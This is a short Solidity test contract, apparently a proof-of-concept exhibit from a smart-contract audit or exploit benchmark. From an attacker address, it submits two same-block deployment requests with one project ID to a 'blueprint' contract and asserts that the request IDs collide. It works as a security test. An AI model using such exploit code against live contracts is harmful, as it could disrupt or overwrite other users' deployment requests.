// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256(bytes("collision-project"));
        string memory payload1 = "payload-one";
        string memory payload2 = "payload-two";
        string memory url = "https://example.com";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid, payload1, url);

        bool secondOk;
        bytes32 req2;
        try blueprint.createProjectIDAndDeploymentRequest(pid, payload2, url) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }
        vm.stopPrank();

        assertTrue(secondOk, "second same-block request reverted");
        assertEq(req1, req2, "requestID collision did not occur");
    }
}
